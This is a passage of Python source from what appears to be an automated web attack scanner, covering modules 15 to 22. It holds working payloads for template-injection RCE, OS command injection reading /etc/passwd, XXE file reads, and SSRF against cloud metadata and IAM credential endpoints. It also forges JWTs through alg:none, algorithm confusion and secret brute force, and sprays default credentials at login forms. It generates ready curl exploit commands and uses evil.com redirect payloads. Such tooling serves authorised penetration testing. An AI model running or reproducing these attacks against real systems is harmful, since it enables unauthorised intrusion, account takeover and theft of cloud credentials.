# ═══ MODULE 15 — SSTI (8 engines, enhanced probes) ════════════════
def ssti_scan(url):
    if _module_skip("ssti"): info("Skipping SSTI (already done)"); return
    section("MODULE 15 — SERVER-SIDE TEMPLATE INJECTION","🧪")

    # Probe → expected output mapping per engine
    SSTI_PROBES = [
        # Jinja2 / Twig / Pebble / Latte: {{7*7}} → 49
        ("{{7*7}}",          "49",   "Jinja2/Twig/Pebble"),
        ("{{7*'7'}}",        "7777777", "Jinja2"),
        # Freemarker: ${7*7} → 49
        ("${7*7}",           "49",   "Freemarker"),
        ("#{7*7}",           "49",   "Freemarker/Spring EL"),
        # Ruby ERB: <%= 7*7 %> → 49
        ("<%= 7*7 %>",       "49",   "Ruby ERB"),
        # Smarty: {7*7} → 49
        ("{7*7}",            "49",   "Smarty"),
        # Mako: ${7*7} → 49
        ("${7*7}",           "49",   "Mako"),
        # Razor (ASP.NET): @(7*7) → 49
        ("@(7*7)",           "49",   "Razor"),
        # Velocity: #set($x=7*7)$x → 49
        ("#set($x=7*7)$x",  "49",   "Velocity"),
        # Tornado: {{7*7}} → 49
        ("{{7*7}}",          "49",   "Tornado"),
        # Expression Language
        ("${7*7}",           "49",   "Spring EL/EL Injection"),
        # Pebble
        ("{{7 * 7}}",        "49",   "Pebble"),
        # Advanced Jinja2 RCE probe
        ("{{config.__class__.__init__.__globals__['os'].popen('id').read()}}",
         "uid=", "Jinja2 RCE"),
        # Freemarker RCE
        ('<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}',
         "uid=", "Freemarker RCE"),
    ]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    ssti_params = ["name","template","msg","message","content","data","input","text","q","search"]
    test_params = dict(params)
    for sp in ssti_params:
        if sp not in test_params:
            test_params[sp] = ["hello"]

    found_ssti = False
    for param in list(test_params.keys())[:6]:
        for payload, expected, engine in SSTI_PROBES:
            tp = dict(test_params)
            tp[param] = [payload]
            test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
            try:
                r = rget(test_url, timeout=TIMEOUT)
                if expected in r.text:
                    sev = "Critical" if "RCE" in engine else "High"
                    vuln(f"SSTI [{engine}] param='{param}' expected='{expected}'", sev)
                    add("ssti", {"param": param, "payload": payload, "engine": engine,
                        "severity": sev,
                        "title": f"SSTI Detected [{engine}] — Parameter '{param}'",
                        "description": f"Template injection confirmed in engine {engine}. Output '{expected}' found in response. This can lead to remote code execution.",
                        "recommendation": "Never pass user input to template rendering functions. Use sandboxed templates. Upgrade to a framework version with safe template handling."})
                    found_ssti = True
            except Exception:
                pass
    if not found_ssti:
        good("No SSTI detected on tested parameters")
    _module_done("ssti")

# ═══ MODULE 16 — COMMAND INJECTION (v9.0: ${IFS}, Windows, more blind) ═
def cmdi_scan(url):
    if _module_skip("cmdi"): info("Skipping CMDi (already done)"); return
    section("MODULE 16 — COMMAND INJECTION","💻")

    # v9.0: Linux, Windows, IFS bypass, blind OOB
    CMDI_PAYLOADS = [
        # Linux basic
        ";id", "|id", "||id", "&id", "&&id",
        ";id;", "|id|", "$(id)", "`id`",
        ";cat /etc/passwd", "|cat /etc/passwd",
        "$(cat /etc/passwd)", "`cat /etc/passwd`",
        # Linux ${IFS} bypass (v9.0)
        ";${IFS}id", "|${IFS}id", "&&${IFS}id",
        ";cat${IFS}/etc/passwd", "`cat${IFS}/etc/passwd`",
        "$(cat${IFS}/etc/passwd)",
        # Encoded separators
        "%0aid", "%0a|id", "%0a;id",
        "%0a%0aid", "id%0a",
        # Windows CMDi (v9.0)
        "& dir", "| dir", "&& dir",
        "; dir", "& whoami", "| whoami",
        "&& whoami", "& ipconfig",
        "| type C:\\windows\\win.ini",
        "& type C:\\windows\\win.ini",
        # PowerShell
        "; Get-Process", "| Get-ChildItem",
        "$(Start-Process cmd)",
        # Blind OOB (v9.0 — no server needed, detect via timing)
        ";sleep 5", "|sleep 5", "&&sleep 5",
        "& timeout /t 5", "| timeout /t 5",
        ";ping -c 5 127.0.0.1", "|ping -c 5 127.0.0.1",
        # Stacked with encoding
        ";id%0a", "%7c id", "%26id%26",
        # Backtick variants
        "`sleep 5`", "$(sleep 5)",
        # Null byte separator
        "%00;id", "\x00|id",
    ]

    CMDI_CONFIRM = ["uid=","root","www-data","apache","nginx","user","bin/",
                    "volume in drive","directory of","volume serial",
                    "win.ini","\\windows\\","get-process","cmdlet"]

    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    cmdi_params = ["cmd","exec","command","run","ping","host","query","input",
                   "dir","path","file","name","search"]
    test_params = dict(params)
    for cp in cmdi_params:
        if cp not in test_params:
            test_params[cp] = ["127.0.0.1"]

    found_cmdi = False
    for param in list(test_params.keys())[:6]:
        for payload in CMDI_PAYLOADS:
            tp = dict(test_params)
            tp[param] = [tp[param][0] + payload]
            test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
            try:
                start = time.time()
                r = rget(test_url, timeout=TIMEOUT)
                elapsed_t = time.time() - start
                body_low = r.text.lower()
                # Confirm via output — anti-false-positive validation
                for sig in CMDI_CONFIRM:
                    if sig in body_low:
                        # Extract lines containing the signature for proof
                        _cmd_lines = [l.strip() for l in r.text.split('\n')
                                      if any(s in l.lower() for s in ["uid=","gid=","root","www-data",
                                             "volume in drive","directory of","cmdlet","get-process"])]
                        if not _cmd_lines:
                            # sig found but no meaningful output lines — likely false positive
                            continue
                        _cmd_output = '\n'.join(_cmd_lines[:15])
                        vuln(f"CMDi CONFIRMED+EXPLOITED param='{param}' — command output captured ({len(_cmd_lines)} lines)", "Critical")
                        add("cmdi", {"param": param, "payload": payload,
                            "severity": "Critical",
                            "title": f"Command Injection CONFIRMED+EXPLOITED [{param}]",
                            "description": f"CONFIRMED: OS command output captured from HTTP response. "
                                           f"Parameter '{param}' executes system commands directly.",
                            "recommendation": "Never pass user input to shell functions. Use language-native APIs. Apply strict input allowlisting.",
                            "evidence": f"=== COMMAND OUTPUT CAPTURED ===\n{_cmd_output}",
                            "curl_cmd": f"curl -s '{test_url}' | grep -iE 'uid=|root|www-data|bin/'",
                            "exploit_cmd": f"curl -s '{parsed.scheme}://{parsed.netloc}{parsed.path}?{param}=;cat+/etc/passwd'"})
                        found_cmdi = True
                        break
                # Blind via timing
                if not found_cmdi and elapsed_t > 4.5 and ("sleep" in payload or "ping" in payload or "timeout" in payload):
                    vuln(f"Blind CMDi (time-based) param='{param}' payload='{payload[:40]}' ({elapsed_t:.1f}s)", "Critical")
                    add("cmdi", {"param": param, "payload": payload,
                        "severity": "Critical",
                        "title": f"Blind Command Injection (Time-based) [{param}]",
                        "description": f"Response delayed {elapsed_t:.1f}s with time-delay payload. Indicates blind OS command injection in parameter '{param}'.",
                        "recommendation": "Never pass user input to system/shell/exec functions. Apply strict input allowlisting.",
                        "curl_cmd": f"time curl -s '{test_url}' -o /dev/null",
                        "exploit_cmd": f"curl -s '{parsed.scheme}://{parsed.netloc}{parsed.path}?{param}=;id'"})
                    found_cmdi = True
            except Exception:
                pass
        if found_cmdi: break
    if not found_cmdi:
        good("No command injection detected on tested parameters")
    _module_done("cmdi")

# ═══ MODULE 17 — XXE INJECTION ════════════════════════════════════
def xxe_scan(url):
    if _module_skip("xxe"): info("Skipping XXE (already done)"); return
    section("MODULE 17 — XXE INJECTION","📄")
    XXE_PAYLOADS = [
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///windows/win.ini">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]><foo>&xxe;</foo>',
        '<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM "file:///etc/passwd"> %xxe;]>',
        # Billion Laughs (DoS)
        '<?xml version="1.0"?><!DOCTYPE lolz [<!ENTITY lol "lol"><!ELEMENT lolz (#PCDATA)><!ENTITY lol1 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">]><lolz>&lol1;</lolz>',
    ]
    XXE_CONFIRM = ["root:x:","root:0","[fonts]","[extensions]","bin/bash","bin/sh","169.254"]
    found_xxe = False
    for payload in XXE_PAYLOADS[:3]:  # skip DoS payload
        try:
            r = rpost(url, data=payload,
                      headers={"Content-Type": "application/xml"}, timeout=10)
            body_low = r.text.lower()
            for sig in XXE_CONFIRM:
                if sig in body_low:
                    vuln(f"XXE confirmed: '{sig}' in response", "High")
                    add("xxe", {"payload": payload[:100], "severity": "High",
                        "title": "XXE Injection Confirmed",
                        "description": f"External entity processed: signature '{sig}' in response.",
                        "recommendation": "Disable external entity processing. Use safe XML parsing libraries. Set FEATURE_SECURE_PROCESSING."})
                    found_xxe = True
                    break
        except Exception:
            pass
    if not found_xxe:
        good("No XXE detected on POST endpoint")
    _module_done("xxe")

# ═══ MODULE 18 — OPEN REDIRECT ═══════════════════════════════════
def open_redirect(url):
    if _module_skip("redirect"): info("Skipping open redirect (already done)"); return
    section("MODULE 18 — OPEN REDIRECT","↗")
    REDIRECT_PARAMS = ["redirect","return","url","next","goto","redir","returnUrl",
                       "redirectUrl","return_url","r","u","link","target","dest","destination"]
    REDIRECT_PAYLOADS = [
        "https://evil.com", "//evil.com", "///evil.com",
        "https:evil.com", "\\/\\/evil.com", "/\\evil.com",
        "javascript:alert(1)", "data:text/html,<script>alert(1)</script>",
        "%2F%2Fevil.com", "https%3A%2F%2Fevil.com",
    ]
    parsed = urlparse(url)
    params = parse_qs(parsed.query)
    all_params = list(params.keys()) + [p for p in REDIRECT_PARAMS if p not in params]
    found_redirect = False
    for param in all_params[:10]:
        for payload in REDIRECT_PAYLOADS[:5]:
            tp = {param: [payload]}
            test_url = parsed._replace(query=urlencode(tp, doseq=True)).geturl()
            try:
                r = rget(test_url, allow_redirects=False, timeout=6)
                loc = r.headers.get("Location","")
                if loc and "evil.com" in loc:
                    vuln(f"Open redirect param='{param}' → {loc}", "Medium")
                    add("redirect", {"param": param, "payload": payload, "redirect_to": loc,
                        "severity": "Medium",
                        "title": f"Open Redirect in Parameter '{param}'",
                        "description": f"Server redirects to '{loc}' when param '{param}' is set to attacker-controlled URL.",
                        "recommendation": "Validate redirect URLs against a whitelist of allowed domains. Never pass user-controlled URLs to redirect functions."})
                    found_redirect = True
            except Exception:
                pass
    # Discovered-endpoint pass: test real linked endpoints/forms, not just the entry URL.
    try:
        if probe_redirect_targets(url):
            found_redirect = True
    except Exception as _edr:
        info(f"Open-redirect discovered-endpoint pass: {_edr}")

    if not found_redirect:
        good("No open redirect detected")
    _module_done("redirect")

# ═══ MODULE 19 — CSRF CHECK ══════════════════════════════════════
def csrf_scan(url):
    if _module_skip("csrf"): info("Skipping CSRF (already done)"); return
    section("MODULE 19 — CSRF PROTECTION CHECK","🛡")
    try:
        r = rget(url)
        body = r.text.lower()
        csrf_tokens = ["csrf","_token","xsrf","authenticity_token","csrfmiddlewaretoken",
                       "__requestverificationtoken"]
        cookie_names = [c.name.lower() for c in r.cookies]
        has_token = any(t in body for t in csrf_tokens)
        has_cookie_csrf = any("csrf" in cn or "xsrf" in cn for cn in cookie_names)
        samesite_set = any(
            "samesite" in str(r.cookies._cookies).lower() for _ in [1])
        has_csp = "content-security-policy" in {k.lower() for k in r.headers}
        if not has_token and not has_cookie_csrf:
            vuln("No CSRF token found in page forms or cookies", "Medium")
            add("csrf", {"severity": "Medium",
                "title": "Missing CSRF Protection",
                "description": "No CSRF token found in forms or cookies. POST endpoints may be vulnerable to cross-site request forgery.",
                "recommendation": "Add synchronizer token pattern (hidden CSRF token in forms). Use SameSite=Strict/Lax on session cookies. Verify Origin/Referer headers on state-changing requests."})
        else:
            good(f"CSRF token present: {'form token' if has_token else 'cookie-based'}")
    except Exception as e:
        err(f"CSRF check: {e}")
    _module_done("csrf")

# ═══ MODULE 20 — SSRF (v9.0: AWS + Azure + GCP + K8s + Oracle Cloud) ═
def ssrf_scan(url):
    if _module_skip("ssrf"): info("Skipping SSRF (already done)"); return
    section("MODULE 20 — SERVER-SIDE REQUEST FORGERY (SSRF)","🔄")

    # Specific, low-false-positive metadata/internal signatures. Each token is
    # distinctive enough that it essentially never appears in an ordinary web
    # page, and a match only counts when it is ABSENT from a baseline request
    # (so generic words reflected from the page cannot trigger a detection).
    SSRF_TARGETS = [
        ("http://169.254.169.254/latest/meta-data/", "AWS IMDS",
            ["ami-id", "instance-id", "instance-type", "public-keys", "block-device-mapping"]),
        ("http://169.254.169.254/latest/meta-data/iam/security-credentials/", "AWS IAM Role",
            ["AccessKeyId", "SecretAccessKey", "SecurityToken", "Expiration"]),
        ("http://metadata.google.internal/computeMetadata/v1/?recursive=true", "GCP Metadata",
            ["numericProjectId", "service-accounts", "oslogin", "default/token"]),
        ("http://169.254.169.254/metadata/instance?api-version=2021-02-01", "Azure IMDS",
            ["subscriptionId", "resourceGroupName", "azEnvironment", "vmId"]),
        ("http://169.254.169.254/metadata/v1.json", "DigitalOcean Metadata",
            ["droplet_id", "dropletId"]),
        ("http://169.254.169.254/opc/v1/instance/", "Oracle Cloud IMDS",
            ["compartmentId", "ociAdName"]),
        ("http://127.0.0.1:6379/", "Localhost Redis", ["+PONG", "-ERR wrong number", "redis_version"]),
        ("http://127.0.0.1:22/", "Localhost SSH", ["SSH-2.0", "OpenSSH"]),
        ("http://127.0.0.1:27017/", "Localhost MongoDB",
            ["It looks like you are trying to access MongoDB over HTTP"]),
    ]

    SSRF_PARAMS = ["url","uri","src","source","dest","destination","redirect","return",
                   "next","target","fetch","load","file","path","document","page",
                   "callback","host","server","proxy","feed","image","img","link","ref"]

    # Concrete test points: discovered endpoints whose parameter looks URL-ish,
    # plus the entry URL with a short SSRF parameter list.
    _points = []
    try:
        for ep, dparams, pname, method in _iter_injection_points(url):
            pl = pname.lower()
            if method == "GET" and (pl in SSRF_PARAMS or any(k in pl for k in
                    ("url","uri","src","link","host","path","dest","redirect","fetch","file","image","callback","proxy","feed"))):
                _points.append((ep, dparams, pname))
    except Exception:
        pass
    _p0 = urlparse(url)
    _q0 = parse_qs(_p0.query)
    _base_params = {k: (v[0] if v else "1") for k, v in _q0.items()}
    for pn in (list(_q0.keys()) + [p for p in SSRF_PARAMS if p not in _q0])[:10]:
        _points.append((url, _base_params, pn))

    def _ssrf_req(ep, params, pname, value):
        data = dict(params); data[pname] = value
        pu = urlparse(ep)
        tu = pu._replace(query=urlencode(data, doseq=True)).geturl()
        return rget(tu, timeout=TIMEOUT)

    found_ssrf = False
    _tested = set()
    for ep, params, param in _points:
        if found_ssrf:
            break
        key = (ep.split("?")[0], param)
        if key in _tested:
            continue
        _tested.add(key)
        try:
            _b = _ssrf_req(ep, params, param, "http://example.com/")
            base_txt = _b.text if _b is not None else ""
        except Exception:
            base_txt = ""
        for target_url, label, strong_sigs in SSRF_TARGETS:
            try:
                r = _ssrf_req(ep, params, param, target_url)
            except Exception:
                continue
            if r is None:
                continue
            body = r.text[:6000]
            # A signature counts only if it appears now, was NOT in the baseline,
            # and is NOT merely part of the injected URL being reflected back.
            hits = [s for s in strong_sigs if s in body and s not in base_txt and s not in target_url]
            if not hits:
                continue
            _proof = "\n".join(l.strip() for l in body.split("\n") if l.strip())[:600]
            vuln(f"SSRF CONFIRMED [{label}] via param='{param}' at {ep.split('?')[0]}", "Critical")
            _tu = urlparse(ep)._replace(query=urlencode({**params, param: target_url}, doseq=True)).geturl()
            add("ssrf", {"param": param, "target": target_url, "label": label,
                "confirmed": True, "severity": "Critical",
                "title": f"SSRF CONFIRMED — {label} Internal Data Extracted",
                "description": f"Server fetched internal URL '{target_url}' via parameter '{param}' at "
                               f"{ep.split('?')[0]}. The response contained metadata-specific tokens "
                               f"({', '.join(hits)}) that were absent from a baseline request to an external host.",
                "recommendation": "Block requests to link-local/metadata IPs (169.254.169.254) and internal ranges. Enforce an egress allowlist and validate URL parameters.",
                "evidence": f"Tokens present only after injection: {hits}\nURL: {target_url}\n\n{_proof}",
                "payload": target_url,
                "url": ep.split("?")[0],
                "curl_cmd": f"curl -s '{_tu}' | head -50"})
            found_ssrf = True
            break
    if not found_ssrf:
        good("No SSRF confirmed on tested parameters")
    _module_done("ssrf")

# ═══ MODULE 21 — JWT VULNERABILITIES (v9.0: 6 checks) ════════════
def jwt_scan(url):
    if _module_skip("jwt"): info("Skipping JWT (already done)"); return
    section("MODULE 21 — JWT VULNERABILITY TESTING","🔑")

    # Look for JWT in cookies, Authorization header responses
    JWT_RE = re.compile(r'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+\.[A-Za-z0-9_-]*')

    try:
        r = rget(url)
        all_text = str(r.headers) + r.text[:5000]
        tokens = JWT_RE.findall(all_text)
        # Also check cookies
        for c in r.cookies:
            tokens += JWT_RE.findall(c.value)
    except Exception as e:
        err(f"JWT scan GET: {e}"); _module_done("jwt"); return

    if not tokens:
        info("No JWT found in response headers or body")
        _module_done("jwt"); return

    good(f"Found {len(tokens)} JWT token(s)")
    for token in tokens[:3]:
        parts = token.split(".")
        if len(parts) != 3:
            continue
        try:
            # Decode header + payload (add padding)
            def _decode(s):
                pad = 4 - len(s) % 4
                return json.loads(_b64.urlsafe_b64decode(s + "=" * pad))
            hdr = _decode(parts[0])
            pay = _decode(parts[1])
            info(f"JWT Header : {json.dumps(hdr)}")
            info(f"JWT Payload: {json.dumps(pay)[:200]}")

            alg = hdr.get("alg","")

            # Check 1: alg:none attack
            none_variants = ["none","None","NONE","nOnE","NoNe"]
            for none_alg in none_variants:
                new_hdr = dict(hdr); new_hdr["alg"] = none_alg
                new_hdr_b64 = _b64.urlsafe_b64encode(json.dumps(new_hdr).encode()).rstrip(b"=").decode()
                forged = f"{new_hdr_b64}.{parts[1]}."
                # Try the forged token
                try:
                    r2 = rget(url, headers={"Authorization": f"Bearer {forged}"}, timeout=6)
                    if r2.status_code not in (401, 403):
                        vuln(f"JWT alg:none accepted (variant: {none_alg})", "Critical")
                        add("jwt", {"token_prefix": token[:30], "attack": "alg:none",
                            "severity": "Critical",
                            "title": "JWT alg:none Accepted — Signature Bypass",
                            "description": f"Server accepted a JWT with alg='{none_alg}' (no signature). Any user can forge tokens and claim any identity or role.",
                            "recommendation": "Explicitly reject tokens with alg=none. Use a JWT library that enforces algorithm allowlisting."})
                        break
                except Exception:
                    pass

            # Check 2: Weak secret brute-force (HS256) — v12.0: expanded 50+ secrets
            if alg == "HS256":
                COMMON_SECRETS = [
                    # Most common
                    "secret","password","123456","admin","key","jwt","token",
                    "supersecret","mysecret","changeme","test","qwerty","pass",
                    "jwtSecret","secretkey","your-256-bit-secret","hs256","hs512",
                    # App/framework defaults
                    "secret_key","app_secret","api_secret","app_key","laravel",
                    "django-insecure-","flask","express","rails","symfony",
                    "spring","node","nestjs","fastapi","nextauth",
                    # Keyboard walks / simple patterns
                    "1234567890","abcdefgh","abcdefghijklmnop","qazwsxedc",
                    "password123","admin123","abc123","12345678","111111",
                    # Common dev placeholders
                    "todo","fixme","hack","dev","development","production","staging",
                    "private","public","shared","global","default","example","sample",
                    "your_secret_key","mysecretpassword","verysecretkey","topsecret",
                    # Short tokens devs sometimes use
                    "s3cr3t","p@ssw0rd","Passw0rd","S3cret","JWT_SECRET","TOKEN",
                ]
                for secret in COMMON_SECRETS:
                    try:
                        sign_input = f"{parts[0]}.{parts[1]}".encode()
                        expected_sig = _b64.urlsafe_b64encode(
                            hmac.new(secret.encode(), sign_input, hashlib.sha256).digest()
                        ).rstrip(b"=").decode()
                        if expected_sig == parts[2]:
                            vuln(f"JWT weak secret found: '{secret}'", "Critical")
                            add("jwt", {"token_prefix": token[:30], "attack": "weak_secret",
                                "secret": secret, "severity": "Critical",
                                "title": f"JWT Signed With Weak Secret: '{secret}'",
                                "description": f"The JWT is signed with a guessable secret '{secret}'. An attacker can forge any token with any claims.",
                                "recommendation": "Use a cryptographically random secret of at least 256 bits. Use asymmetric RS256/ES256 for production."})
                            break
                    except Exception:
                        pass

            # Check 3: RS256 → HS256 algorithm confusion (v12.0: active test)
            if alg == "RS256":
                info("JWT RS256 detected — attempting algorithm confusion (RS256→HS256)")
                _alg_confused = False
                # Try to fetch JWKS / public key from common well-known endpoints
                _parsed_url = urlparse(url)
                _base = f"{_parsed_url.scheme}://{_parsed_url.netloc}"
                _jwks_paths = ["/.well-known/jwks.json", "/.well-known/openid-configuration",
                               "/oauth/certs", "/api/auth/keys", "/auth/keys", "/jwks"]
                for _jpath in _jwks_paths:
                    try:
                        _jr = rget(_base + _jpath, timeout=5)
                        if _jr.status_code == 200 and ("keys" in _jr.text or "BEGIN PUBLIC" in _jr.text):
                            # Got a JWKS — craft HS256 token using public key as secret
                            _pub_data = _jr.text.encode()
                            _new_hdr_alg = dict(hdr); _new_hdr_alg["alg"] = "HS256"
                            if "kid" in _new_hdr_alg: del _new_hdr_alg["kid"]
                            _nh_b64 = _b64.urlsafe_b64encode(json.dumps(_new_hdr_alg).encode()).rstrip(b"=").decode()
                            _sig = _b64.urlsafe_b64encode(
                                hmac.new(_pub_data[:512], f"{_nh_b64}.{parts[1]}".encode(), hashlib.sha256).digest()
                            ).rstrip(b"=").decode()
                            _forged_hs = f"{_nh_b64}.{parts[1]}.{_sig}"
                            _rtest = rget(url, headers={"Authorization": f"Bearer {_forged_hs}"}, timeout=6)
                            if _rtest.status_code not in (401, 403):
                                _alg_confused = True
                                vuln("JWT RS256→HS256 Algorithm Confusion CONFIRMED — server accepted forged HS256 token", "Critical")
                                add("jwt", {"token_prefix": token[:30], "attack": "rs256_to_hs256_confusion",
                                    "severity": "Critical",
                                    "title": "JWT Algorithm Confusion CONFIRMED (RS256→HS256)",
                                    "description": f"Server accepted an HS256-signed token using the public key from {_jpath} as the HMAC secret. Full authentication bypass is possible.",
                                    "recommendation": "Lock JWT library to accept ONLY RS256. Never allow HS256 on RSA-keyed endpoints.",
                                    "evidence": f"JWKS at {_base+_jpath} | Forged HS256 token accepted (HTTP {_rtest.status_code})"})
                            break
                    except Exception:
                        continue
                if not _alg_confused:
                    warn("JWT RS256 — algorithm confusion risk flagged (could not auto-confirm: no accessible JWKS)")
                    add("jwt", {"token_prefix": token[:30], "attack": "alg_confusion",
                        "severity": "Medium",
                        "title": "JWT RS256 → HS256 Algorithm Confusion Risk",
                        "description": "JWT uses RS256. If the server accepts HS256 tokens signed with the public key as secret, an attacker can forge tokens. Manual test recommended.",
                        "recommendation": "Explicitly configure JWT library to only accept RS256. Reject HS256 tokens on RSA-keyed endpoints."})

            # Check 4: kid header injection (v9.0)
            if "kid" in hdr:
                kid_val = hdr["kid"]
                sql_kid = "' OR '1'='1"
                path_kid = "../../../dev/null"
                for bad_kid in [sql_kid, path_kid]:
                    new_hdr2 = dict(hdr); new_hdr2["kid"] = bad_kid
                    new_hdr2_b64 = _b64.urlsafe_b64encode(json.dumps(new_hdr2).encode()).rstrip(b"=").decode()
                    forged2 = f"{new_hdr2_b64}.{parts[1]}.{parts[2]}"
                    try:
                        r3 = rget(url, headers={"Authorization": f"Bearer {forged2}"}, timeout=6)
                        if r3.status_code not in (401, 403):
                            vuln(f"JWT kid header injection accepted: kid='{bad_kid[:30]}'", "High")
                            add("jwt", {"token_prefix": token[:30], "attack": "kid_injection",
                                "kid_payload": bad_kid, "severity": "High",
                                "title": "JWT kid Header Injection",
                                "description": f"Server accepted JWT with malicious kid header value '{bad_kid}'. kid is used to look up signing keys — SQLi or path traversal in kid can allow key manipulation.",
                                "recommendation": "Validate and sanitize the kid header value. Use a predefined key store. Never use kid values in SQL queries or file paths."})
                            break
                    except Exception:
                        pass

            # Check 5: jku/x5u header injection (v9.0)
            for jku_hdr in ("jku", "x5u"):
                if jku_hdr in hdr:
                    jku_val = hdr[jku_hdr]
                    warn(f"JWT contains {jku_hdr}='{jku_val}' — remote JWKS URL. Verify server validates this URL.")
                    add("jwt", {"token_prefix": token[:30], "attack": f"{jku_hdr}_injection",
                        "severity": "High",
                        "title": f"JWT {jku_hdr.upper()} Header Present — Remote Key URL",
                        "description": f"JWT header contains {jku_hdr}='{jku_val}'. If the server fetches keys from this URL without validation, an attacker can host a JWKS with their own key.",
                        "recommendation": f"Reject JWTs with {jku_hdr} headers unless the URL is in a strict allowlist. Pin the JWKS URL server-side."})

            # Check 6: Expiry check
            exp = pay.get("exp")
            if exp:
                exp_dt = datetime.datetime.utcfromtimestamp(exp)
                now = datetime.datetime.utcnow()
                if exp_dt < now:
                    warn(f"JWT token is expired (exp: {exp_dt.isoformat()})")
                    add("jwt", {"token_prefix": token[:30], "attack": "expired_accepted",
                        "severity": "Medium",
                        "title": "Expired JWT Token — Check If Server Rejects",
                        "description": f"JWT expired at {exp_dt.isoformat()}. Test if server still accepts expired tokens.",
                        "recommendation": "Server must validate the exp claim on every request. Never accept expired tokens."})
                else:
                    info(f"JWT expiry: {exp_dt.isoformat()} (valid)")
            else:
                vuln("JWT has no expiry (exp) claim", "Medium")
                add("jwt", {"token_prefix": token[:30], "attack": "no_expiry",
                    "severity": "Medium",
                    "title": "JWT Has No Expiry Claim",
                    "description": "No exp claim in JWT. Tokens never expire — a stolen token is valid forever.",
                    "recommendation": "Always set exp claim. Implement token rotation and revocation mechanisms."})

        except Exception as ex:
            err(f"JWT decode: {ex}")
    _module_done("jwt")

# ═══ MODULE 22 — AUTH BYPASS (v9.0: 50+ creds + SQL truncation + Unicode) ═
def authn_bypass(url):
    if _module_skip("authn_bypass"): info("Skipping auth bypass (already done)"); return
    section("MODULE 22 — AUTHENTICATION BYPASS","🔓")

    # v9.0: 50+ default credential pairs
    DEFAULT_CREDS = [
        # Generic
        ("admin","admin"), ("admin","password"), ("admin","1234"), ("admin","12345"),
        ("admin","123456"), ("admin","admin123"), ("admin","pass"), ("admin",""),
        ("administrator","administrator"), ("administrator","admin"), ("administrator","password"),
        ("root","root"), ("root","toor"), ("root","password"), ("root","admin"), ("root",""),
        ("user","user"), ("user","password"), ("user","1234"), ("guest","guest"),
        ("guest","password"), ("test","test"), ("test","password"), ("demo","demo"),
        # Web applications
        ("admin","changeme"), ("admin","letmein"), ("admin","secret"),
        ("admin","admin@123"), ("admin","P@ssw0rd"), ("admin","Admin@123"),
        # Databases
        ("sa","sa"), ("sa","password"), ("sa",""), ("sa","admin"),    # MSSQL
        ("postgres","postgres"), ("postgres","password"), ("postgres",""),  # PostgreSQL
        ("mysql","mysql"), ("dbadmin","dbadmin"),
        # Network devices
        ("cisco","cisco"), ("cisco","admin"), ("enable","enable"),
        ("manager","manager"), ("operator","operator"),
        # CMS
        ("admin","wordpress"), ("admin","joomla"), ("admin","drupal"),
        ("wp-admin","wp-admin"), ("webmaster","webmaster"),
        # IoT / Embedded
        ("pi","raspberry"), ("ubnt","ubnt"), ("admin","1111"), ("admin","0000"),
        ("admin","888888"), ("666666","666666"), ("support","support"),
    ]

    # v9.0: SQL truncation bypass payloads
    SQL_TRUNCATION = [
        ("admin               x", "anything"),  # trailing spaces
        ("admin\x00", "anything"),              # null byte truncation
        ("admin%00", "anything"),
    ]

    # v9.0: Unicode normalization bypass
    UNICODE_BYPASS = [
        ("ａｄｍｉｎ", "admin"),          # fullwidth chars
        ("ADMIN", "admin"),                # case insensitivity
        ("Admin", "admin"),
        ("\u0041\u0064\u006d\u0069\u006e", "admin"),  # Unicode escapes → "Admin"
    ]

    LOGIN_PATHS = ["/login", "/admin/login", "/wp-login.php", "/administrator/",
                   "/admin/", "/panel/login", "/user/login", "/auth/login",
                   "/signin", "/account/login", "/portal/login"]
    LOGIN_FIELDS = [
        ("username","password"), ("user","pass"), ("email","password"),
        ("login","password"), ("uname","passwd"), ("usr","pwd"),
        ("username","passwd"), ("user_name","password"),
    ]

    base = url.rstrip("/")
    # Detect login form
    login_url = None
    for path in LOGIN_PATHS:
        try:
            r = rget(base + path, timeout=6)
            if r.status_code == 200 and any(x in r.text.lower() for x in
                ["password","login","signin","username","email"]):
                login_url = base + path
                break
        except Exception:
            pass
    if not login_url:
        login_url = url

    info(f"Testing {len(DEFAULT_CREDS)} credential pairs + truncation/unicode bypass at {login_url}")
    found_bypass = False

    # Try default credentials
    for user, passwd in DEFAULT_CREDS:
        for uf, pf in LOGIN_FIELDS[:3]:
            try:
                r = rpost(login_url, data={uf: user, pf: passwd}, timeout=TIMEOUT,
                          allow_redirects=True)
                body_low = r.text.lower()
                if r.status_code in (200, 302) and any(x in body_low for x in
                    ["logout","dashboard","welcome","profile","admin","success","panel"]):
                    if not any(x in body_low for x in
                        ["invalid","wrong","failed","incorrect","error","try again"]):
                        vuln(f"Default credentials work: {user}:{passwd}", "Critical")
                        add("authn_bypass", {"username": user, "password": passwd,
                            "url": login_url, "severity": "Critical",
                            "title": f"Default Credentials Work: {user}:{passwd}",
                            "description": f"Login succeeded with default credentials {user}:{passwd} at {login_url}.",
                            "recommendation": "Change all default credentials immediately. Implement account lockout after 5 failed attempts. Use strong password policies."})
                        found_bypass = True
                        break
            except Exception:
                pass
        if found_bypass: break

    # v9.0: SQL truncation bypass
    if not found_bypass:
        for user, passwd in SQL_TRUNCATION:
            for uf, pf in LOGIN_FIELDS[:2]:
                try:
                    r = rpost(login_url, data={uf: user, pf: passwd}, timeout=TIMEOUT,
                              allow_redirects=True)
                    body_low = r.text.lower()
                    if any(x in body_low for x in ["logout","dashboard","welcome"]):
                        if not any(x in body_low for x in ["invalid","failed","error"]):
                            vuln(f"Auth bypass via SQL truncation: user='{user[:20]}'", "Critical")
                            add("authn_bypass", {"username": user, "password": passwd,
                                "url": login_url, "severity": "Critical",
                                "title": "Authentication Bypass via SQL Truncation",
                                "description": f"Login succeeded with SQL truncation payload. Username '{user[:30]}' was truncated to 'admin'.",
